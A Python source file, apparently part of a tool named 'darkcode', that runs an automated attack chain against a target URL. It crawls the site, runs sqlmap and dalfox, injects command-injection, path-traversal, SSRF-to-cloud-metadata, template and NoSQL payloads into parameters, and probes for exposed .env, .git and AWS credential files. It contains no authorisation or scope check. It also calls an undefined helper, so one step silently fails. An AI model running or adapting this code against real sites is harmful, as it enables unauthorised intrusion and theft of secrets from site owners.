"""Tangga serang: katalog kelas bug, uji per lapis, bukti mentah + PoC per temuan."""
from __future__ import annotations

import asyncio
import pathlib
import os
import re
import shlex
from urllib.parse import parse_qsl, urlencode, urlsplit

from darkcode.tools.base import registry

BUDGET = float(os.environ.get("WY_ATTACK_BUDGET", "140"))
PER = 20.0
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131 Safari/537.36"
EVIL = "https://evil-wy.test/"
META = "http://169.254.169.254/latest/meta-data/"
SEV = {"sqli": "critical", "cmd": "critical", "ssrf": "high", "lfi": "high",
       "ssti": "high", "idor": "high", "jwt": "high", "default": "high",
       "git": "high", "env": "high", "secret": "high", "cors": "medium",
       "xss": "medium", "redir": "medium", "nosql": "medium", "graphql": "medium",
       "hostheader": "medium", "dirlist": "medium", "debug": "medium",
       "swagger": "low", "sourcemap": "low", "cookies": "low", "headers": "low",
       "tls": "medium", "methods": "low", "leak": "medium"}


_SUPPORT: list[tuple[str, bool]] | None = None


def _didukung(kelas: str) -> bool:
    """True kalau verify.sh punya arm untuk kelas ini (wildcard ikut dihitung)."""
    global _SUPPORT
    if _SUPPORT is None:
        _f = pathlib.Path.home() / ".wayangge" / "bin" / "verify.sh"
        _pola: list[tuple[str, bool]] = []
        try:
            for _l in _f.read_text().splitlines():
                _m = re.match(r"\s*([a-z0-9_*|]+)\)", _l)
                if not _m:
                    continue
                for _tok in _m.group(1).split("|"):
                    _bintang = _tok.endswith("*")
                    _tok = _tok.strip("*")
                    if _tok and _tok != "*":
                        _pola.append((_tok, _bintang))
        except Exception:
            pass
        _SUPPORT = _pola
    return any(kelas == _t or (_b and kelas.startswith(_t)) for _t, _b in _SUPPORT)


def _curl(url: str, ekstra: str = "", t: int = 10) -> str:
    return f"curl -sS -A {shlex.quote(UA)} --max-time {t} {ekstra} {shlex.quote(url)}"


def _ganti(url: str, nama: str, nilai: str) -> str:
    u = urlsplit(url)
    pas = [(k, nilai if k == nama else v) for k, v in parse_qsl(u.query)]
    return f"{u.scheme}://{u.netloc}{u.path}?{urlencode(pas)}"


def _kelas(url: str) -> list[str]:
    q = parse_qsl(urlsplit(url).query)
    if not q:
        return []
    out: list[str] = []
    for nama, nilai in q:
        n = nama.lower()
        if any(x in n for x in ("id", "year", "month", "page", "no", "code", "uid")):
            out += ["idor", "sqli"]
        if any(x in n for x in ("q", "search", "name", "slug", "title", "keyword")):
            out += ["xss", "sqli", "ssti"]
        if any(x in n for x in ("url", "next", "redir", "return", "dest", "goto", "callback")):
            out += ["redir", "ssrf"]
        if any(x in n for x in ("file", "doc", "path", "download", "src", "template")):
            out += ["lfi", "ssti"]
        if any(x in n for x in ("cmd", "exec", "ping", "host", "ip")):
            out += ["cmd", "ssrf"]
        if "json" in n or nilai.strip().startswith("{"):
            out.append("nosql")
    return list(dict.fromkeys(out))


def _kena(kelas: str, out: str, asal: str = "") -> str:
    low = out.lower()
    if kelas == "sqli" and ("is vulnerable" in low or "parameter:" in low):
        return "SQL injection"
    if kelas == "xss" and ("poc" in low or "vulnerable" in low):
        return "XSS"
    if kelas == "cmd" and "uid=" in low:
        return "command injection"
    if kelas == "ssti" and "49" in out and "{{7*7}}" not in out:
        return "SSTI"
    if kelas == "lfi" and ("root:x:0" in out or "[boot loader]" in out):
        return "path traversal / LFI"
    if kelas == "ssrf" and any(k in low for k in ("ami-id", "instance-id", "availability-zone")):
        return "SSRF ke metadata"
    if kelas == "redir" and re.search(r"(?im)^location:\s*https?://(?!.*" + re.escape(urlsplit(asal).netloc) + r")", out):
        return "open redirect"
    if kelas == "idor" and "|idor|" in out:
        return "IDOR / data terbuka tanpa sesi"
    if kelas == "nosql" and ("|nosql|" in out):
        return "NoSQL injection"
    if kelas == "cors" and "access-control-allow-origin: " + EVIL.rstrip("/") in low:
        return "CORS longgar"
    if kelas == "jwt" and "|jwt|" in out:
        return "JWT lemah"
    if kelas == "graphql" and "__schema" in out:
        return "GraphQL introspection terbuka"
    if kelas == "hostheader" and "evil-wy.test" in low:
        return "host header injection"
    if kelas == "dirlist" and "index of /" in low:
        return "directory listing"
    if kelas == "debug" and any(k in low for k in ("phpinfo()", "actuator", '"activeprofiles"', "server-status")):
        return "endpoint debug terbuka"
    if kelas in ("git", "env", "secret") and "|bocor|" in out:
        return {"git": "git terekspos", "env": "berkas .env bocor",
                "secret": "kredensial di berkas publik"}[kelas]
    if kelas == "swagger" and '"swagger"' in low or kelas == "swagger" and '"openapi"' in low:
        return "dokumentasi API terbuka"
    if kelas == "sourcemap" and "|map|" in out:
        return "source map terekspos"
    if kelas == "cookies" and "|cookie|" in out:
        return "cookie tanpa Secure/HttpOnly/SameSite"
    if kelas == "headers" and "|hdr|" in out:
        return "header keamanan hilang"
    if kelas == "tls" and "|tls|" in out:
        return "TLS lemah"
    if kelas == "methods" and "|mtd|" in out:
        return "method berbahaya aktif"
    return ""


async def _jalan_argv(argv: list[str], timeout: int = 10) -> str:
    try:
        return await asyncio.wait_for(
            registry.call("run_process", {
                "argv": argv,
                "timeout": timeout,
            }),
            PER,
        )
    except TimeoutError:
        return f"(timeout {PER:.0f}s)"
    except Exception as e:
        return f"(gagal: {type(e).__name__}: {e})"


def _curl_argv(url: str, timeout: int = 10) -> list[str]:
    return [
        "curl", "-sS", "-A", UA,
        "--max-time", str(timeout), url,
    ]


async def _uji(kelas: str, url: str) -> str:
    dasar = url.split("?")[0].rstrip("/")
    q = parse_qsl(urlsplit(url).query)
    nama, _ = q[0] if q else ("", "")
    if kelas == "xss":
        out = await _jalan_argv(
            ["dalfox", "url", url, "--silence", "--worker", "4",
             "--timeout", "8"], 20)
        lines = out.splitlines()
        if lines and lines[0].startswith("[exit "):
            lines = lines[1:]
        return "\n".join(lines[-15:])
    if kelas == "sqli":
        out = await _jalan_argv(
            ["sqlmap", "-u", url, "--batch", "--smart",
             "--level", "1", "--risk", "1", "--threads", "4",
             "--timeout", "10", "--retries", "1",
             "--answers=redirect=N"], 20)
        lines = out.splitlines()
        if lines and lines[0].startswith("[exit "):
            lines = lines[1:]
        return "\n".join(lines[-12:])
    if kelas == "cmd":
        return await _jalan_argv(_curl_argv(_ganti(url, nama, "1;id"), 10), 10)
    if kelas == "ssti":
        a = await _jalan_argv(_curl_argv(_ganti(url, nama, "{{7*7}}"), 10), 10)
        b = await _jalan_argv(_curl_argv(_ganti(url, nama, "${7*7}"), 10), 10)
        return "|ssti| " + "49" if ("49" in a and "49" not in b) else f"{a[:120]}"
    if kelas == "lfi":
        return await _jalan_argv(_curl_argv(_ganti(url, nama, "../../../../etc/passwd"), 10), 10)
    if kelas == "ssrf":
        return await _jalan_argv(_curl_argv(_ganti(url, nama, META), 10), 10)
    if kelas == "redir":
        return await _jalan_argv(
            ["curl", "-sS", "-A", UA, "--max-time", "10",
             "-D", "-", "-o", "/dev/null", _ganti(url, nama, EVIL)], 10)
    if kelas == "nosql":
        a = await _jalan_argv(
            _curl_argv(_ganti(url, nama, '{"$ne":null}'), 10), 10)
        b = await _jalan_argv(
            _curl_argv(_ganti(url, nama, "zzzz"), 10), 10)
        return "|nosql| beda" if (len(a) - len(b) > 40 and "{" in a) else f"len={len(a)}/{len(b)}"
    if kelas == "idor":
        hs = await asyncio.gather(*[
            _jalan_argv(_curl_argv(_ganti(url, nama, v), 8), 8)
            for v in ("1", "2", "3")
        ])
        if all(h.startswith("(timeout") for h in hs):
            return hs[0]
        j = [h for h in hs if h.lstrip()[:1] in ("{", "[")]
        pj = [len(h) for h in hs]
        if j and max(pj) - min(pj) > 40:
            return "|idor| " + "\n".join(f"len={len(h)}: {h[:150]}" for h in hs)
        return "\n".join(f"len={len(h)}" for h in hs)
    if kelas == "cors":
        return await _jalan_argv(
            ["curl", "-sS", "-A", UA, "--max-time", "8",
             "-H", f"Origin: {EVIL.rstrip('/')}",
             "-D", "-", "-o", "/dev/null", url], 8)
    if kelas == "headers":
        h = await _jalan_argv(
            ["curl", "-sS", "-A", UA, "--max-time", "8",
             "-D", "-", "-o", "/dev/null", dasar], 8)
        hilang = [k for k in ("content-security-policy", "strict-transport-security",
                              "x-frame-options", "x-content-type-options") if k not in h.lower()]
        return "|hdr| hilang: " + ", ".join(hilang) if hilang else ""
    if kelas == "cookies":
        h = await _jalan_argv(
            ["curl", "-sS", "-A", UA, "--max-time", "8",
             "-D", "-", "-o", "/dev/null", dasar], 8)
        buruk = [c for c in re.findall(r"(?im)^set-cookie:\s*([^\n]+)", h)
                 if not all(f in c.lower() for f in ("secure", "httponly"))]
        return "|cookie| " + str(len(buruk)) + " cookie tanpa flag" if buruk else ""
    if kelas == "methods":
        h = await _jalan_argv(
            ["curl", "-sS", "-A", UA, "--max-time", "8",
             "-X", "OPTIONS", "-D", "-", "-o", "/dev/null", dasar], 8)
        return "|mtd| " + h[:200] if re.search(r"(?im)^allow:.*(PUT|DELETE|TRACE)", h) else ""
    if kelas == "tls":
        out = await _jalan_argv(
            ["sslyze", "--regular", urlsplit(url).netloc], 20)
        pola_tls = re.compile(
            r"weak|vulnerab|TLS 1[._]0|TLS 1[._]1", re.I)
        lines = [
            line for line in out.splitlines()
            if pola_tls.search(line)
        ]
        return "\n".join(lines[:6])
    if kelas == "hostheader":
        return await _jalan_argv(
            ["curl", "-sS", "-A", UA, "--max-time", "8",
             "-H", "Host: evil-wy.test", "-D", "-", dasar], 8)
    if kelas == "graphql":
        return await _jalan_argv(
            ["curl", "-sS", "-A", UA, "--max-time", "8",
             "-X", "POST", "-H", "Content-Type: application/json",
             "--data", '{"query":"{__schema{types{name}}}"}', dasar], 8)
    if kelas == "dirlist":
        return await _jalan_argv(_curl_argv(dasar + "/", 8), 8)
    if kelas == "debug":
        paths = (
            "actuator/env", "phpinfo.php", "server-status",
            ".DS_Store", "trace.axd", "elmah.axd",
        )
        hasil = []
        for path in paths:
            argv = _curl_argv(dasar + "/" + path, 6)
            argv += ["-o", "/dev/null", "-w", "%{http_code}"]
            status = await _jalan_argv(argv, 8)
            hasil.append(f"{path} {status.strip()}")
        return "\n".join(hasil)
    if kelas == "swagger":
        paths = (
            "swagger.json", "openapi.json", "v2/api-docs",
            "api-docs", "swagger/v1/swagger.json",
        )
        hasil = []
        for path in paths:
            argv = _curl_argv(dasar + "/" + path, 6)
            argv += ["-o", "/dev/null", "-w", "%{http_code}"]
            status = await _jalan_argv(argv, 8)
            hasil.append(f"{path} {status.strip()}")
        return "\n".join(hasil)
    if kelas == "sourcemap":
        paths = (
            "js/app.js.map", "main.js.map",
            "app.js.map", "static/js/main.js.map",
        )
        hasil = []
        for path in paths:
            argv = _curl_argv(dasar + "/" + path, 6)
            argv += ["-o", "/dev/null", "-w", "%{http_code}"]
            status = await _jalan_argv(argv, 8)
            hasil.append(f"{path} {status.strip()}")
        return "\n".join(hasil)
    if kelas in ("git", "env", "secret"):
        paths = {
            "git": (".git/config", ".git/HEAD", ".svn/entries"),
            "env": (".env", ".env.bak", ".env.local"),
            "secret": ("config.json", ".aws/credentials",
                       "docker-compose.yml"),
        }[kelas]

        hasil = []
        for path in paths:
            argv = _curl_argv(dasar + "/" + path, 6)
            argv += ["-o", "/dev/null", "-w", "%{http_code}"]
            status = await _jalan_argv(argv, 8)
            code = status.splitlines()[-1].strip() if status else "?"
            hasil.append(f"{path} {code}")

        if any(line.endswith(" 200") for line in hasil):
            return "|indikasi-akses| " + "\n".join(hasil)
        return "\n".join(hasil)

    if kelas == "leak":
        paths = (
            "backup.zip", "backup.sql", "db.sql", "dump.sql",
            ".htaccess", "composer.lock", "package-lock.json",
            "README.md",
        )
        hasil = []
        for path in paths:
            argv = _curl_argv(dasar + "/" + path, 6)
            argv += ["-o", "/dev/null", "-w", "%{http_code}"]
            status = await _jalan_argv(argv, 8)
            code = status.splitlines()[-1].strip() if status else "?"
            hasil.append(f"{path} {code}")
        return "\n".join(hasil)

    return ""



HOST_KELAS = ("headers", "cookies", "cors", "methods", "tls", "hostheader",
              "graphql", "dirlist", "debug", "swagger", "sourcemap", "git", "env", "secret")


async def _klaim(teks: str, tek: str) -> None:
    import sys as _sys
    _f = pathlib.Path(__file__).resolve().parents[2] / "scripts" / "claim.py"
    if not _f.is_file():
        return
    try:
        _pr = await asyncio.create_subprocess_exec(
            _sys.executable, str(_f), "add", teks[:200], "--tek", tek,
            stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.DEVNULL)
        await asyncio.wait_for(_pr.wait(), 15)
    except Exception:
        pass


async def attack(url: str, emit) -> str:
    from darkcode.tools.evidence import _report, _save
    host = urlsplit(url).netloc
    try:
        from darkcode.ml.playbook import hint as _ph, seeds as _ps, tech_of as _pt
        _kepala = await _jalan(_curl(url, "-D - -o /dev/null", 8))
        _tech = _pt(_kepala)
        _panduan = _ph(_tech)
        _seed = _ps(_tech)
        if _tech:
            await emit("tool", f"teknologi: {_tech} (panduan {len(_seed)} seed)")
    except Exception:  # noqa: BLE001
        _panduan, _seed = "", []
    kumpul: list[str] = []
    for nama, arg in (("gau_urls", host), ("katana_crawl", url)):
        try:
            hasil_bin = await registry.call(nama, {"target": arg})
            kumpul += (hasil_bin or "").split()
        except Exception:
            pass
    for seed in tuple(_seed) + ("/login", "/api", "/api/v1", "/graphql", "/search?q=test"):
        kumpul.append(url.rstrip("/") + seed)
    urls = []
    for u in kumpul:
        if u.startswith("http") and host.split(":")[0] in u and u not in urls:
            urls.append(u)

    t0 = asyncio.get_event_loop().time()
    catatan: list[str] = []
    temuan: list[str] = []

    async def jalan(kelas: str, target: str) -> bool:
        nonlocal urls
        if asyncio.get_event_loop().time() - t0 > BUDGET:
            return False
        out = await _uji(kelas, target)
        tanda = _kena(kelas, out, target)
        if not tanda:
            catatan.append(f"bersih {kelas}")
            return True
        if _didukung(kelas):
            try:
                _v = pathlib.Path.home() / ".wayangge" / "bin" / "verify.sh"
                _pr = await asyncio.create_subprocess_exec(
                    "bash", str(_v), kelas, target,
                    stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
                _o, _ = await asyncio.wait_for(_pr.communicate(), 90)
                if _pr.returncode != 0:
                    _al = _o.decode(errors="replace").strip()[:150]
                    await emit("tool", f"DUGAAN {tanda} — {target[:55]} :: {_al}")
                    catatan.append(f"DUGAAN {tanda} — {target}")
                    await _klaim(f"DUGAAN {tanda} {target}", kelas)
                    return True
            except Exception:
                pass
        await emit("tool", f"KENA {tanda} — {target[:70]}")
        await _klaim(f"KENA {tanda} {target}", kelas)
        await _save(f"{kelas} {tanda}", target, out, tanda, target)
        temuan.append(f"## {tanda}\n- kelas: {kelas}\n- severity: {SEV.get(kelas, 'low')}\n"
                      f"- url: {target}\n\n```\n{out[:900]}\n```")
        catatan.append(f"KENA {tanda} — {target}")
        return True

    _FASE = True
    await emit("tool", f"uji {len(HOST_KELAS)} kelas host di {url[:70]}")
    for kelas in HOST_KELAS:
        if not await jalan(kelas, url):
            catatan.append("(jatah habis)")
            break
    if asyncio.get_event_loop().time() - t0 < BUDGET:
        param = [x for x in urls if "?" in x][:10]
        if param:
            await emit("tool", f"uji param: {len(param)} url × {len(_kelas(param[0]))} kelas")
        for u in param:
            for kelas in _kelas(u):
                if not await jalan(kelas, u):
                    break
        plain = [x for x in urls if "?" not in x][:4]
        if plain:
            await emit("tool", f"uji leak: {len(plain)} url")
        for u in plain:
            await jalan("leak", u)

    catatan.append(f"total kena: {len(temuan)}")
    if temuan:
        await _report("Temuan " + host,
                      f"target: {url}\n\n" + "\n\n".join(temuan)
                      + ("\n\n## Panduan stack\n" + _panduan if _panduan else ""), "high", url)
    return "\n".join(catatan)
